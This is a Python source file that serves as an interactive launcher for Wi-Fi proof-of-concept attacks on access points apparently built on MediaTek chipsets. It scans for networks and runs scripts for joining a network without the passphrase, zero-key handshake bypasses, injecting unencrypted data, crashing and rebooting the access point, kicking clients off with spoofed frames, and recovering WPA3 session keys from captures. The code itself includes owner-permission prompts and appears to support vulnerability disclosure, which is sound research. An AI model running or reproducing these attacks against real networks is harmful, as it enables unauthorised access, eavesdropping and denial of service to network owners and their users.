#!/usr/bin/env python3
"""Interactive front-end for the proofs of concept: scan, pick a network, pick a proof, follow the prompts.

    sudo python3 run.py                  (or without sudo if inject and tcpdump carry CAP_NET_RAW)
    python3 run.py --offline             (passive state search on a recorded capture; no interface)

It only drives the numbered scripts in this directory; each of them can also be run directly (see --help of each).
Use it only against equipment you own or are authorised to test. Two of the proofs reboot the access point.
"""
import argparse, os, shutil, struct, subprocess, sys, tempfile, threading, time
HERE = os.path.dirname(os.path.abspath(__file__)); sys.path.insert(0, HERE)
from mtkpoc import dot11 as d
from mtkpoc.air import injector_supports_batch

AKM_NAMES = {1: '802.1X', 2: 'PSK', 4: 'FT-PSK', 6: 'PSK-SHA256', 8: 'SAE', 9: 'FT-SAE', 18: 'OWE', 24: 'SAE-EXT'}
MTK_OUIS = (bytes.fromhex('000c43'), bytes.fromhex('000ce7'))          # Ralink / MediaTek vendor elements seen in beacons
CONTROL_STA = '02:00:00:00:01:09'
DHCP_HOSTNAME = 'this-shouldnt-happen'


def ask(prompt, default=None):
    try: s = input(prompt + (' [%s]' % default if default else '') + ': ').strip()
    except EOFError: sys.exit('\naborted')
    return s or (default or '')


def choose(title, rows, allow_none=False):
    print('\n' + title)
    for i, r in enumerate(rows, 1): print('  %2d  %s' % (i, r))
    while True:
        s = ask('number' + (' (Enter to skip)' if allow_none else ''))
        if not s and allow_none: return None
        if s.isdigit() and 1 <= int(s) <= len(rows): return int(s) - 1


class Sniffer:
    """All management and data frames on the interface's current channel, through tcpdump. Receive only."""
    def __init__(self, tcpdump, iface):
        self.nets = {}; self.clients = {}; self.sae = {}; self.assoc_ok = {}; self.lock = threading.Lock()
        self.proc = subprocess.Popen([tcpdump, '-i', iface, '--immediate-mode', '-U', '-w', '-', 'type mgt or type data'],
                                     stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        threading.Thread(target=self._run, daemon=True).start()

    def _run(self):
        f = self.proc.stdout; h = f.read(24)
        if len(h) < 24: return
        link = struct.unpack('<I', h[20:24])[0]
        while True:
            rh = f.read(16)
            if len(rh) < 16: return
            p = f.read(struct.unpack('<I', rh[8:12])[0])
            if link == 127 and len(p) >= 4: p = p[struct.unpack('<H', p[2:4])[0]:]
            if len(p) >= 24:
                with self.lock: self._frame(p)

    def _frame(self, p):
        now = time.time(); a1, a2, a3 = p[4:10], p[10:16], p[16:22]
        if p[0] == 0x80 and len(p) > 36:
            n = self.nets.setdefault(a2, dict(ssid='', ch=None, akms=[], pmf='', wps=False, mtk=False, n=0)); n['n'] += 1
            i = 36
            while i + 2 <= len(p):
                t, l = p[i], p[i + 1]; v = p[i + 2:i + 2 + l]; i += 2 + l
                if t == 0: n['ssid'] = v.decode(errors='replace')
                elif t == 3 and l: n['ch'] = v[0]
                elif t == 48 and l >= 8:
                    try:
                        pc = struct.unpack('<H', v[6:8])[0]; o = 8 + 4 * pc; ac = struct.unpack('<H', v[o:o + 2])[0]
                        n['akms'] = [v[o + 2 + 4 * k + 3] for k in range(ac)]
                        caps = struct.unpack('<H', v[o + 2 + 4 * ac:o + 4 + 4 * ac])[0] if len(v) >= o + 4 + 4 * ac else 0
                        n['pmf'] = 'required' if caps & 0x40 else 'capable' if caps & 0x80 else 'off'
                    except (struct.error, IndexError): pass
                elif t == 221 and v[:4] == bytes.fromhex('0050f204'): n['wps'] = True
                elif t == 221 and v[:3] in MTK_OUIS: n['mtk'] = True
            return
        if p[0] == 0xb0 and len(p) >= 30 and struct.unpack('<H', p[24:26])[0] == 3 and a1 == a3: self.sae[(a1, a2)] = now        # SAE frame, station -> AP
        if p[0] == 0x10 and len(p) >= 30 and a2 == a3 and struct.unpack('<H', p[26:28])[0] == 0: self.assoc_ok[(a2, a1)] = now     # association accepted
        if (p[0] & 0x0c) == 0x08 and (p[1] & 3) == 1 and not a2[0] & 1: self.clients[(a1, a2)] = now                               # To-DS data: a1 = BSSID

    def clients_of(self, bssid, within=30):
        with self.lock: return sorted((s, time.time() - t) for (b, s), t in self.clients.items() if b == bssid and time.time() - t < within)

    def close(self): self.proc.terminate()


def sec(n):
    a = '/'.join(AKM_NAMES.get(x, str(x)) for x in n['akms']) or 'open or WPA1'
    return a + (', PMF ' + n['pmf'] if n['akms'] else '')


def run(script, args, common):
    cmd = [sys.executable, os.path.join(HERE, script)] + common + args
    print('\n$ ' + ' '.join(cmd) + '\n'); sys.stdout.flush(); subprocess.call(cmd)


def capture_sae_login(tcpdump, iface, sn, bssid, ssid, timeout=120):
    """Record management frames until a WPA3 login of the selected network is seen; return the pcap path."""
    fd, path = tempfile.mkstemp(prefix='sae_login_', suffix='.pcap')
    os.close(fd)
    p = subprocess.Popen([tcpdump, '-i', iface, '--immediate-mode', '-U', '-w', path, 'type mgt'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    seen = False
    try:
        print('\nConnect a device to "%s" with the correct passphrase NOW. Waiting up to %d s for a WPA3 login ...' % (
            ssid, timeout))
        t0 = time.time()
        while time.time() - t0 < timeout:
            time.sleep(1)
            with sn.lock:
                seen = any(b == bssid and t > t0 and (bssid, s) in sn.sae
                           for (b, s), t in sn.assoc_ok.items())
            if seen: break
        if seen:
            time.sleep(3)          # let the AP's commit and the confirm frames reach the capture
        else:
            print('No WPA3 login seen.')
    finally:
        p.terminate()
        try: p.wait(timeout=5)
        except subprocess.TimeoutExpired: p.kill(); p.wait()
    if not seen:
        os.unlink(path)
        return None
    print('Captured the login to %s' % path)
    return path


def ensure_injector(path):
    """Use a current multi-frame injector, rebuilding/falling back to the bundled one when possible."""
    bundled = os.path.join(HERE, 'inject')
    source = os.path.join(HERE, 'inject.c')
    if injector_supports_batch(path): return path
    same = os.path.realpath(path) == os.path.realpath(bundled)
    if (same or not injector_supports_batch(bundled)) and os.path.isfile(source):
        print('The bundled injector is missing or stale; rebuilding it with multi-frame --frame support ...')
        try:
            r = subprocess.run(['make', '-C', HERE, '-B'], capture_output=True, text=True)
        except OSError as e:
            sys.exit('could not run make to build %s: %s' % (bundled, e))
        if r.returncode != 0 or not injector_supports_batch(bundled):
            sys.exit('could not build %s:\n%s' % (bundled, (r.stdout + r.stderr).strip()))
    if same and injector_supports_batch(bundled): return bundled
    if injector_supports_batch(bundled):
        print('WARNING: %s is missing or has no multi-frame --frame support; using the bundled injector %s' % (
            path, bundled))
        return bundled
    if not os.path.exists(path):
        sys.exit('injector not found: %s\nBuild it first:  make -C %s' % (path, HERE))
    sys.exit('injector %s does not support multi-frame --frame injection. Rebuild it from the current '
             'inject.c, or use the bundled injector: %s' % (path, bundled))


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--iface'); ap.add_argument('--inject', default=os.path.join(HERE, 'inject'))
    ap.add_argument('--tcpdump', default=os.environ.get('TCPDUMP', 'tcpdump'))
    ap.add_argument('--scan-only', action='store_true', help='list the networks heard and exit (transmits nothing)')
    ap.add_argument('--offline', action='store_true',
                    help='passive offline proofs on a recorded capture: no monitor interface, no scanning, no transmissions')
    a = ap.parse_args()
    print(__doc__)
    if a.offline:
        if ask('Do you own this access point or have written permission to test it? (yes/no)') != 'yes': sys.exit('stopping')
        while True:
            k = choose('Offline proofs (passive; nothing is transmitted):', [
                'recover the SAE session key from a passive capture (state search)',
                'quit'])
            if k == 1: break
            cap = ask('path of a capture with one complete WPA3 login')
            if not cap: continue
            if not os.path.isfile(cap): print('not a file: %s' % cap); continue
            b = ask('BSSID of the AP in the capture (Enter to detect it)')
            run('sae_state_search.py', ['--pcap', cap] + (['--bssid', b] if b else []), [])
        return
    if not a.scan_only:
        if ask('Do you own this access point or have written permission to test it? (yes/no)') != 'yes': sys.exit('stopping')
        a.inject = ensure_injector(a.inject)
    if not (shutil.which(a.tcpdump) or os.path.exists(a.tcpdump)): sys.exit('tcpdump not found')
    if not a.iface:
        mons = [i for i in os.listdir('/sys/class/net') if open('/sys/class/net/%s/type' % i).read().strip() == '803']
        if not mons: sys.exit('no monitor-mode interface found. Create one, for example:\n  iw dev wlan0 set type monitor && ip link set wlan0 up && iw dev wlan0 set channel <channel of the AP>')
        a.iface = mons[0] if len(mons) == 1 else mons[choose('Monitor-mode interfaces:', mons)]
    print('\nInterface %s. It must already be tuned to the access point\'s channel; this program does not change channels.' % a.iface)
    sn = Sniffer(a.tcpdump, a.iface)
    while True:
        print('Listening for beacons for 4 s ...'); time.sleep(4)
        with sn.lock: nets = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
        if nets or a.scan_only: break
        if ask('No beacons heard on this channel. Retune the interface and press Enter to scan again (q to quit)') == 'q': sys.exit()
    rows = ['%s  %-28s ch %-3s %-24s%s%s' % (d.macs(b), n['ssid'] or '(hidden)', n['ch'] or '?', sec(n),
            '  WPS element' if n['wps'] else '', '  MediaTek/Ralink element' if n['mtk'] else '') for b, n in nets]
    if a.scan_only:
        print('\nNetworks heard on this channel:'); [print('  ' + r) for r in rows]; sn.close(); return
    k = choose('Networks heard on this channel:', rows)
    bssid, net = nets[k]; ssid = net['ssid'] or ask('SSID of the hidden network')
    common = ['--iface', a.iface, '--bssid', d.macs(bssid), '--inject', a.inject, '--tcpdump', a.tcpdump]; wssid = ['--ssid', ssid]
    psk, sae = 2 in net['akms'] or 6 in net['akms'], 8 in net['akms']
    menu = [
        ('association without the passphrase (WPS element)', True, ''),
        ('zero-key handshake through the WPS-element association (no router access)', psk or sae, 'needs a WPA2-PSK or SAE network'),
        ('zero-key handshake from the address of a WPA3 client that has left', sae, 'needs an SAE network and one real client'),
        ('unencrypted data accepted before the handshake completes', psk, 'needs a network with WPA2-PSK enabled'),
        ('crash: OWE NULL pointer (REBOOTS THE ACCESS POINT)', psk or sae, ''),
        ('crash: message-4 NULL pointer (REBOOTS THE ACCESS POINT)', psk, 'needs a network with WPA2-PSK enabled'),
        ('remove a connected client with one spoofed Authentication frame', True, ''),
        ('remove a connected client with one 4-address frame (stopped by GL.iNet 4.11.x)', True, ''),
        ('unprotected action frame accepted in the name of a PMF client (category top bit)', True, ''),
        ('recover the session key of a captured WPA3 login (passive state search)', sae, 'needs an SAE network'),
    ]
    while True:
        k = choose('Selected: %s "%s" (%s). Proofs:' % (d.macs(bssid), ssid, sec(net)),
                   ['%s%s' % (t, '' if ok else '   [not applicable: %s]' % why) for t, ok, why in menu] + ['quit'])
        if k == len(menu): break
        if not menu[k][1]: print('not applicable to this network: ' + menu[k][2]); continue
        if k == 0:
            print('\nOptional: also send 3 unencrypted ARP requests. ' + 'The proof marks success with an ARP entry on the access point, so it needs two addresses separated by a space: an IP in the access point\'s LAN range that no device uses, then the access point\'s own LAN IP (what a connected device shows as gateway/router; GL.iNet default 192.168.8.1, so for example "192.168.8.214 192.168.8.1").')
            ips = ask('"<unused LAN IP> <AP LAN IP>" (Enter to skip)')
            run('01_wps_ie_assoc_bypass.py', wssid + (['--arp'] + ips.split() if len(ips.split()) == 2 else []), common)
        elif k == 1:
            print(('\nThe rootless success test sends one CCMP-encrypted ARP request per candidate. ' +
                   'After the reply it pings the AP and requests a DHCP lease over the same session, using host name '
                   '"%s" so the router lists it. It needs an unused IP in the access point\'s LAN range, then the '
                   'access point\'s own LAN IP (what a connected device shows as gateway/router; GL.iNet default '
                   '192.168.8.1).') % DHCP_HOSTNAME)
            ips = ask('"<unused LAN IP> <AP LAN IP>"', '192.168.8.214 192.168.8.1').split()
            if len(ips) != 2: continue
            print(('\nClock: passively sniff an ordinary message 1 for 15 s, then use the target beacon TSF. ' +
                   'Reconnect a legitimate client to "%s" now if one is available. No client needs to join when ' +
                   'the beacon TSF model is valid; no router access is used either way.') % ssid)
            print('\nAfter the lease the session can stay online, so the router\'s Clients page lists "%s" as an '
                  'online wireless client (it needs the station associated and traffic from it). Without this the '
                  'script deauthenticates right after the lease and the client never appears online.' % DHCP_HOSTNAME)
            while True:
                hold = ask('seconds to keep the session online ("inf" = until Ctrl-C, 0 = do not hold)', 'inf')
                try:
                    if float(hold) >= 0: break
                except ValueError: pass
            clock = ['--clock-timeout', '15', '--dhcp-hostname', DHCP_HOSTNAME]
            if float(hold) > 0: clock += ['--hold', hold]
            if psk and sae: clock += ['--mixed-mode']
            elif psk: clock += ['--wpa2']
            run('02_zero_pmk_wps_path.py', wssid + ['--arp'] + ips + clock, common)
        elif k == 2:
            print('\nStep 1 of 3. Control: the same request from an address that never logged in (expected: refused).')
            run('03_stale_sae_zero_pmk.py', wssid + ['--sta', CONTROL_STA], common)
            print('Step 2 of 3. Connect a device to "%s" with the correct passphrase NOW. Waiting up to 2 minutes for a WPA3 login ...' % ssid)
            t0 = time.time(); sta = None
            while time.time() - t0 < 120 and sta is None:
                time.sleep(1)
                with sn.lock:
                    c = [s for (b, s), t in sn.assoc_ok.items() if b == bssid and t > t0 and (bssid, s) in sn.sae]
                if c: sta = c[-1]
            if sta is None:
                s = ask('No login seen. Enter the address of a client that has logged in since the AP started (Enter to cancel)')
                if not s: continue
                sta = d.mac(s)
            print('Login seen from %s.\nStep 3 of 3. Now DISCONNECT that device (switch its Wi-Fi off). Waiting until it has been silent for 15 s ...' % d.macs(sta))
            while True:
                time.sleep(1)
                with sn.lock: last = sn.clients.get((bssid, sta), 0)
                if time.time() - last > 15: break
            print('Device is silent. Running the proof from its address, without the passphrase.')
            run('03_stale_sae_zero_pmk.py', wssid + ['--sta', d.macs(sta)], common)
        elif k == 3:
            print('\nThe proof marks success with an ARP entry on the access point, so it needs two addresses separated by a space: an IP in the access point\'s LAN range that no device uses, then the access point\'s own LAN IP (what a connected device shows as gateway/router; GL.iNet default 192.168.8.1, so for example "192.168.8.214 192.168.8.1").')
            ips = ask('"<unused LAN IP> <AP LAN IP>"', '192.168.8.214 192.168.8.1').split()
            if len(ips) == 2: run('04_preauth_plaintext_data.py', wssid + ips, common)
        elif k in (4, 5):
            if ask('This REBOOTS the access point and disconnects everyone on it. Type REBOOT to continue') != 'REBOOT': continue
            if k == 4: run('05_owe_null_deref_crash.py', wssid + ['--form', 'wpa2' if psk else 'wpa3', '--confirm-crash'], common)
            else: run('06_msg4_null_deref_crash.py', wssid + ['--confirm-crash'], common)
        elif k == 9:
            cap = capture_sae_login(a.tcpdump, a.iface, sn, bssid, ssid)
            if cap: run('sae_state_search.py', ['--pcap', cap, '--bssid', d.macs(bssid)], [])
        else:
            print('\nConnect the device %s and let it send some traffic. Looking for active clients (10 s) ...' % (
                'whose address is to be used (a WPA3 client; it stays connected)' if k == 8 else 'that is to be removed')); time.sleep(10)
            cl = sn.clients_of(bssid)
            if cl:
                i = choose('Active clients of this network:', ['%s  last heard %.0f s ago' % (d.macs(s), age) for s, age in cl], allow_none=True)
                v = d.macs(cl[i][0]) if i is not None else ask('victim address (Enter to cancel)')
            else: v = ask('No client traffic heard. Enter the victim address (Enter to cancel)')
            if not v: continue
            if k == 6:
                alg = ask('Algorithm: 1 = sent to the victim\'s own network (works against PMF clients); 0 = only when the selected network is ANOTHER network of the same AP', '1')
                run('07_auth_frame_client_removal.py', ['--victim', v, '--alg', alg], common)
            elif k == 7: run('08_four_address_client_removal.py', wssid + ['--victim', v], common)
            else: run('09_pmf_category_bit.py', wssid + ['--victim', v], common)
    sn.close()


if __name__ == '__main__':
    main()
